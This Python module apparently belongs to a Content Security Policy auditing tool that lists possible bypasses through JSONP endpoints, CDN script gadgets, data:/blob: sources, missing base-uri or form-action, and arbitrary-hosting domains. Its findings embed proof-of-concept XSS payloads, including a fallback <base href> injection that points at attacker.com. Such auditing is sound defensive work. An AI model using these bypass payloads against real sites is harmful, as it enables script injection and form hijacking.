"""CSP bypass enumeration engine — finds potential bypasses based on whitelisted domains and sources."""

from __future__ import annotations

import json
import logging
import re
import time
from fnmatch import fnmatchcase
from functools import lru_cache
from pathlib import Path

import httpx

from .models import Finding, Policy, Severity, SourceScope, SourceType, parse_host_source
from .parser import parse

logger = logging.getLogger(__name__)

_DATA_DIR = Path(__file__).parent / "data"


@lru_cache(maxsize=1)
def _load_jsonp_endpoints() -> dict:
    with open(_DATA_DIR / "jsonp_endpoints.json") as f:
        return json.load(f)


@lru_cache(maxsize=1)
def _load_cdn_gadgets() -> dict:
    with open(_DATA_DIR / "cdn_gadgets.json") as f:
        return json.load(f)


@lru_cache(maxsize=1)
def _load_bypass_patterns() -> dict:
    with open(_DATA_DIR / "bypass_patterns.json") as f:
        return json.load(f)


@lru_cache(maxsize=1)
def _load_verification() -> dict:
    with open(_DATA_DIR / "verification.json") as f:
        return json.load(f)


def _verification_note(key: str) -> str:
    """When the maintainers last saw a database entry work.

    Written by tools/check_bypass_db.py. Keys are ``domain/path`` for JSONP
    endpoints and ``domain#library`` for gadgets.
    """
    entry = _load_verification().get(key)
    if entry is None:
        return "Database entry never verified."
    if entry["status"] == "live":
        return f"Database entry last verified: {entry['checked']}."
    reason = {
        "unreachable": "the host did not respond",
        "unconfirmed": "the host responded, but not with the expected script",
    }[entry["status"]]
    note = f"Database entry not confirmed on {entry['checked']}: {reason}."
    if entry.get("verified"):
        note += f" It last worked on {entry['verified']}."
    return note


def find_bypasses(
    policy: Policy,
    *,
    check_live: bool = False,
    timeout: float = 5.0,
    probe_delay: float = 0.0,
) -> list[Finding]:
    """Enumerate potential CSP bypasses for a given policy.

    Args:
        policy: The parsed CSP policy to check.
        check_live: If True, probe JSONP endpoints to verify they are live.
        timeout: HTTP timeout for live checks (seconds).
        probe_delay: Seconds to sleep between live-probe HTTP requests. Useful
            for being polite to third-party JSONP hosts when a policy has many
            whitelisted domains. Only applies when ``check_live`` is True.
    """
    if not policy.directives:
        return []

    findings: list[Finding] = []
    findings.extend(_check_jsonp_bypasses(policy))
    findings.extend(_check_cdn_gadgets(policy))
    findings.extend(_check_data_uri_bypass(policy))
    findings.extend(_check_blob_uri_bypass(policy))
    findings.extend(_check_base_uri_bypass(policy))
    findings.extend(_check_form_action_bypass(policy))
    findings.extend(_check_unsafe_inline_csp2_bypass(policy))
    findings.extend(_check_arbitrary_hosting_bypass(policy))

    if check_live:
        findings = _verify_live_endpoints(findings, timeout=timeout, probe_delay=probe_delay)

    return findings


def find_bypasses_header(
    header: str, *, check_live: bool = False, probe_delay: float = 0.0
) -> list[Finding]:
    """Convenience: parse a raw CSP header and find bypasses."""
    from .parser import parse_list

    policies = parse_list(header)
    if not policies:
        return find_bypasses(parse(header), check_live=check_live, probe_delay=probe_delay)
    findings: list[Finding] = []
    for policy in policies:
        findings.extend(find_bypasses(policy, check_live=check_live, probe_delay=probe_delay))
    return findings


def check_domain_jsonp(domain: str) -> list[dict]:
    """Look up known JSONP endpoints for a domain."""
    endpoints = _load_jsonp_endpoints()
    domain = domain.lower().strip()
    return endpoints.get(domain, [])


def check_domain_gadgets(domain: str) -> list[dict]:
    """Look up known CDN script gadgets for a domain."""
    gadgets = _load_cdn_gadgets()
    domain = domain.lower().strip()
    return gadgets.get(domain, [])


_DEFAULT_PORTS = (None, "*", "80", "443")


def _domain_matches(source_host: str, db_domain: str) -> bool:
    """Check if a CSP host source matches a database domain on the default port.

    ``*.googleapis.com`` matches ``maps.googleapis.com`` but, as CSP specifies,
    not ``googleapis.com`` itself. Paths are not considered here.
    """
    parts = parse_host_source(source_host)
    if parts is None or parts.port not in _DEFAULT_PORTS:
        return False
    domain = db_domain.lower()
    if parts.host.startswith("*."):
        return domain.endswith(parts.host[1:])
    return parts.host == domain


def _version(text: str) -> tuple[int, ...] | None:
    match = re.search(r"\d+(?:\.\d+)+", text)
    return tuple(int(n) for n in match.group().split(".")) if match else None


def _path_allows(source: str, db_path: str | None, max_safe_version: str | None = None) -> bool:
    """Check if the path in a CSP host source, if any, still admits *db_path*.

    CSP ignores query strings, treats a trailing slash as a prefix, and anything
    else as one exact file. Database paths may have ``*`` where a version goes.
    A source pinned to a version at or above *max_safe_version* does not match.
    """
    parts = parse_host_source(source)
    path = parts.path if parts else None
    if path is None or path == "/":
        return True
    if db_path is None:
        return False

    wanted = db_path.split("?", 1)[0].split("/")
    allowed = path.split("/")
    if path.endswith("/"):
        allowed.pop()
        if len(allowed) >= len(wanted):
            return False
    elif len(allowed) != len(wanted):
        return False

    for have, pattern in zip(allowed, wanted):
        if not fnmatchcase(have, pattern):
            return False
        if "*" in pattern and max_safe_version:
            pinned = _version(have)
            if pinned is not None and pinned >= (_version(max_safe_version) or ()):
                return False
    return True


def _script_load_scopes(policy: Policy) -> list[SourceScope]:
    """Source lists that can govern <script src>, the one CSP3 enforces first.

    Lists with ``'strict-dynamic'`` are left out: browsers ignore their hosts and
    schemes, so nothing in them can be used as a bypass.
    """
    return sorted(
        (
            scope
            for scope in policy.source_scopes("script-src", "script-src-elem")
            if not scope.has("'strict-dynamic'")
        ),
        key=lambda scope: bool(scope.overridden_by),
    )


def _get_script_host_sources(policy: Policy) -> list[tuple[SourceScope, str]]:
    """Host sources that can load scripts, each with the directive it came from.

    A host listed in both script-src and script-src-elem is returned once, for
    the directive that governs, so it is neither reported nor probed twice.
    """
    hosts: dict[str, tuple[SourceScope, str]] = {}
    for scope in _script_load_scopes(policy):
        for source in scope.sources:
            if source.source_type == SourceType.HOST:
                hosts.setdefault(source.raw.lower(), (scope, source.raw))
    return list(hosts.values())


def _open_https_script_scopes(policy: Policy) -> list[tuple[SourceScope, str]]:
    """Script-load scopes that allow every HTTPS origin, with the token that does so.

    ``https:``, ``http:`` (which also matches HTTPS URLs), ``*``, and host
    wildcards such as ``https://*`` admit every host in the JSONP/CDN databases.
    """
    opened: list[tuple[SourceScope, str]] = []
    for scope in _script_load_scopes(policy):
        token = None
        for source in scope.sources:
            raw = source.raw.lower()
            if source.source_type == SourceType.WILDCARD or raw == "*":
                token = source.raw
                break
            parts = parse_host_source(source.raw)
            if raw in ("https:", "http:") or (
                parts is not None
                and parts.host == "*"
                # The database endpoints are all served on the default HTTPS port.
                and parts.port in _DEFAULT_PORTS
                and parts.path in (None, "/")
            ):
                token = source.raw
        if token is not None:
            opened.append((scope, token))
    return opened


# --- Individual bypass checks ---


def _check_jsonp_bypasses(policy: Policy) -> list[Finding]:
    """Check whitelisted domains against known JSONP endpoints."""
    findings = []
    endpoints_db = _load_jsonp_endpoints()
    hosts = _get_script_host_sources(policy)
    seen: set[tuple[str, str, str]] = set()

    def add_jsonp(scope: SourceScope, host: str, db_domain: str, endpoints: list) -> None:
        for ep in endpoints:
            key = (scope.directive, db_domain, ep["path"])
            if key in seen:
                continue
            seen.add(key)
            findings.append(
                scope.finding(
                    severity=Severity.HIGH,
                    title=f"JSONP bypass via {db_domain}",
                    description=(
                        f"The whitelisted source '{host}' matches {db_domain} which has "
                        f"a known JSONP endpoint: {ep['path']}\n"
                        f"Notes: {ep['notes']}\n\n"
                        f"Payload: <script src='https://{db_domain}{ep['path'].replace('CALLBACK', 'alert(document.domain)//')}'></script>\n\n"
                        f"{_verification_note(db_domain + ep['path'])}"
                    ),
                    bypass_type="jsonp",
                )
            )

    for scope, host in hosts:
        for db_domain, endpoints in endpoints_db.items():
            if _domain_matches(host, db_domain):
                reachable = [ep for ep in endpoints if _path_allows(host, ep["path"])]
                add_jsonp(scope, host, db_domain, reachable)

    for scope, token in _open_https_script_scopes(policy):
        for db_domain, endpoints in endpoints_db.items():
            add_jsonp(scope, token, db_domain, endpoints)
    return findings


def _check_cdn_gadgets(policy: Policy) -> list[Finding]:
    """Check whitelisted CDN domains for known script gadgets."""
    findings = []
    gadgets_db = _load_cdn_gadgets()
    hosts = _get_script_host_sources(policy)
    seen: set[tuple[str, str, str]] = set()

    def add_gadgets(scope: SourceScope, host: str, db_domain: str, gadgets: list) -> None:
        for gadget in gadgets:
            key = (scope.directive, db_domain, gadget["library"])
            if key in seen:
                continue
            seen.add(key)
            version_info = ""
            if gadget.get("max_safe_version"):
                version_info = f" (versions < {gadget['max_safe_version']})"

            findings.append(
                scope.finding(
                    severity=Severity.HIGH,
                    title=f"Script gadget: {gadget['library']} on {db_domain}{version_info}",
                    description=(
                        f"The whitelisted source '{host}' matches {db_domain} which hosts "
                        f"{gadget['library']}.\n"
                        f"Technique: {gadget['technique']}\n"
                        f"Payload: {gadget['payload']}\n"
                        f"Notes: {gadget['notes']}\n\n"
                        f"{_verification_note(db_domain + '#' + gadget['library'])}"
                    ),
                    bypass_type="cdn_gadget",
                    references=gadget.get("references", []),
                )
            )

    for scope, host in hosts:
        for db_domain, gadgets in gadgets_db.items():
            if _domain_matches(host, db_domain):
                reachable = [
                    g
                    for g in gadgets
                    if _path_allows(host, g["vulnerable_path"], g.get("max_safe_version"))
                ]
                add_gadgets(scope, host, db_domain, reachable)

    for scope, token in _open_https_script_scopes(policy):
        for db_domain, gadgets in gadgets_db.items():
            add_gadgets(scope, token, db_domain, gadgets)
    return findings


def _check_data_uri_bypass(policy: Policy) -> list[Finding]:
    """Provide concrete bypass payloads if data: can load scripts."""
    for scope in _script_load_scopes(policy):
        if not scope.has("data:"):
            continue
        patterns = _load_bypass_patterns()
        pattern = patterns.get("data_uri_script", {})
        payloads = pattern.get("payloads", [])
        return [
            scope.finding(
                severity=Severity.CRITICAL,
                title="data: URI script injection bypass",
                description=(
                    f"data: in {scope.directive} allows direct script injection.\n\n"
                    "Payloads:\n" + "\n".join(f"  {p}" for p in payloads)
                ),
                bypass_type="data_uri",
            )
        ]
    return []


def _check_blob_uri_bypass(policy: Policy) -> list[Finding]:
    """Provide concrete bypass payloads if blob: can load scripts."""
    for scope in _script_load_scopes(policy):
        if not scope.has("blob:"):
            continue
        patterns = _load_bypass_patterns()
        pattern = patterns.get("blob_uri_script", {})
        payloads = pattern.get("payloads", [])
        return [
            scope.finding(
                severity=Severity.HIGH,
                title="blob: URI script injection bypass",
                description=(
                    f"blob: in {scope.directive} allows blob-based script creation (requires existing JS execution).\n\n"
                    "Payloads:\n" + "\n".join(f"  {p}" for p in payloads)
                ),
                bypass_type="blob_uri",
            )
        ]
    return []


def _check_base_uri_bypass(policy: Policy) -> list[Finding]:
    """Provide bypass payload if base-uri is missing."""
    if not policy.has_directive("base-uri"):
        patterns = _load_bypass_patterns()
        pattern = patterns.get("base_uri_injection", {})
        payloads = pattern.get("payloads", [])
        return [
            Finding(
                severity=Severity.MEDIUM,
                title="<base> tag injection (missing base-uri)",
                description=(
                    "Without base-uri, injecting a <base> tag redirects all relative URL loads.\n\n"
                    "Payload: "
                    + (payloads[0] if payloads else "<base href='https://attacker.com/'>")
                ),
                bypass_type="base_uri",
            )
        ]
    return []


def _check_form_action_bypass(policy: Policy) -> list[Finding]:
    """Provide bypass payload if form-action is missing."""
    if not policy.has_directive("form-action"):
        patterns = _load_bypass_patterns()
        pattern = patterns.get("form_action_hijack", {})
        payloads = pattern.get("payloads", [])
        return [
            Finding(
                severity=Severity.MEDIUM,
                title="Form hijacking (missing form-action)",
                description=(
                    "Without form-action, forms can submit to attacker-controlled endpoints.\n\n"
                    "Payloads:\n" + "\n".join(f"  {p}" for p in payloads)
                ),
                bypass_type="form_action",
            )
        ]
    return []


def _check_unsafe_inline_csp2_bypass(policy: Policy) -> list[Finding]:
    """Flag unsafe-inline + nonce/hash as a CSP2 downgrade bypass."""
    sources = policy.effective_sources("script-src")
    has_unsafe_inline = any(s.raw.lower() == "'unsafe-inline'" for s in sources)
    has_nonce_or_hash = any(s.source_type in (SourceType.NONCE, SourceType.HASH) for s in sources)
    if has_unsafe_inline and has_nonce_or_hash:
        return [
            Finding(
                severity=Severity.MEDIUM,
                title="CSP2 downgrade: unsafe-inline honored over nonce/hash",
                description=(
                    "This policy uses both 'unsafe-inline' and nonce/hash in script-src. "
                    "CSP3 browsers ignore unsafe-inline when nonce/hash is present, but "
                    "CSP2 browsers (older Chrome, Firefox, Safari) still honor unsafe-inline.\n\n"
                    "Payload: <script>alert(document.domain)</script>"
                ),
                directive="script-src",
                bypass_type="csp2_downgrade",
            )
        ]
    return []


_ARBITRARY_HOSTING_DOMAINS = frozenset(
    {
        "pastebin.com",
        "paste.ee",
        "ideone.com",
        "jsbin.com",
        "codepen.io",
        "jsfiddle.net",
        "plnkr.co",
        "surge.sh",
        "netlify.app",
        "vercel.app",
        "pages.dev",
        "workers.dev",
        "web.app",
        "firebaseapp.com",
    }
)


def _check_arbitrary_hosting_bypass(policy: Policy) -> list[Finding]:
    """Flag domains where anyone can host arbitrary JS."""
    findings = []
    hosts = _get_script_host_sources(policy)
    seen: set[tuple[str, str]] = set()

    for scope, host in hosts:
        parts = parse_host_source(host)
        # A path limits the source to one project, which others cannot publish to.
        if parts is None or parts.path not in (None, "/"):
            continue
        host_lower = parts.host

        for domain in _ARBITRARY_HOSTING_DOMAINS:
            if host_lower == domain or host_lower.endswith("." + domain):
                seen.add((scope.directive, domain))
                findings.append(
                    scope.finding(
                        severity=Severity.CRITICAL,
                        title=f"Arbitrary JS hosting on {domain}",
                        description=(
                            f"The whitelisted source '{host}' allows loading scripts from {domain}, "
                            f"where anyone can host arbitrary content. An attacker can host malicious "
                            f"JS on this domain and load it via the CSP whitelist."
                        ),
                        bypass_type="arbitrary_hosting",
                    )
                )
                break  # One finding per host

    # Also check wildcard patterns
    for scope, host in hosts:
        parts = parse_host_source(host)
        if parts is not None and parts.host.startswith("*.") and parts.path in (None, "/"):
            base = parts.host[2:]
            for domain in _ARBITRARY_HOSTING_DOMAINS:
                if domain == base or domain.endswith("." + base):
                    seen.add((scope.directive, domain))
                    findings.append(
                        scope.finding(
                            severity=Severity.CRITICAL,
                            title=f"Wildcard '{host}' covers arbitrary hosting domain {domain}",
                            description=(
                                f"The wildcard source '{host}' in {scope.directive} covers {domain}, "
                                f"where anyone can host arbitrary content."
                            ),
                            bypass_type="arbitrary_hosting",
                        )
                    )
                    break

    for scope, token in _open_https_script_scopes(policy):
        for domain in sorted(_ARBITRARY_HOSTING_DOMAINS):
            if (scope.directive, domain) in seen:
                continue
            seen.add((scope.directive, domain))
            findings.append(
                scope.finding(
                    severity=Severity.CRITICAL,
                    title=f"Arbitrary JS hosting on {domain}",
                    description=(
                        f"The whitelisted source '{token}' allows loading scripts from {domain}, "
                        f"where anyone can host arbitrary content. An attacker can host malicious "
                        f"JS on this domain and load it via the CSP whitelist."
                    ),
                    bypass_type="arbitrary_hosting",
                )
            )

    return findings


def probe_jsonp_endpoint(url: str, *, timeout: float = 5.0) -> bool:
    """Probe a JSONP endpoint to check if it responds with executable JS.

    Returns True if the endpoint appears to reflect the callback parameter.

    Network/SSL/DNS/timeout failures are treated as "not verified" and logged at
    DEBUG level — enable logging to diagnose probes that come back UNVERIFIED.
    """
    try:
        resp = httpx.get(url, timeout=timeout, follow_redirects=True)
        if resp.history:
            chain = " -> ".join(str(r.url) for r in resp.history)
            logger.debug("Probe %s followed redirects: %s -> %s", url, chain, resp.url)
        content_type = resp.headers.get("content-type", "")
        body = resp.text[:500]
        # Check if callback was reflected — look for our marker in the response
        if resp.status_code == 200 and ("cspProbe" in body or "javascript" in content_type.lower()):
            return True
    except (httpx.HTTPError, httpx.TimeoutException) as exc:
        logger.debug("Probe %s failed: %s: %s", url, type(exc).__name__, exc)
    return False


def _verify_live_endpoints(
    findings: list[Finding], *, timeout: float = 5.0, probe_delay: float = 0.0
) -> list[Finding]:
    """Filter JSONP findings by probing endpoints to see if they are live.

    Non-JSONP findings are passed through unchanged. JSONP findings are annotated
    with [LIVE] or [UNVERIFIED] in the title.

    Args:
        findings: Findings produced by :func:`find_bypasses`.
        timeout: Per-request HTTP timeout in seconds.
        probe_delay: Seconds to sleep between probes. Skipped before the first
            probe and after the last one.
    """
    verified: list[Finding] = []
    probe_count = 0

    for f in findings:
        if f.bypass_type != "jsonp":
            verified.append(f)
            continue

        # Extract the domain and path from the description to build a probe URL
        # The description contains the payload URL — extract and probe it
        desc = f.description
        probe_url = None

        # Look for the JSONP URL pattern in the description
        if "https://" in desc:
            start = desc.index("https://")
            end = desc.find("'", start)
            if end == -1:
                end = desc.find("<", start)
            if end == -1:
                end = desc.find("\n", start)
            if end > start:
                probe_url = desc[start:end]
                # Replace alert payload with a safe probe marker
                probe_url = probe_url.replace("alert(document.domain)//", "cspProbe//")

        if probe_url:
            if probe_delay > 0 and probe_count > 0:
                time.sleep(probe_delay)
            probe_count += 1
            is_live = probe_jsonp_endpoint(probe_url, timeout=timeout)
            status = "[LIVE]" if is_live else "[UNVERIFIED]"
        else:
            status = "[UNVERIFIED]"

        verified.append(
            Finding(
                severity=f.severity,
                title=f"{status} {f.title}",
                description=f.description,
                directive=f.directive,
                bypass_type=f.bypass_type,
                references=f.references,
            )
        )

    return verified
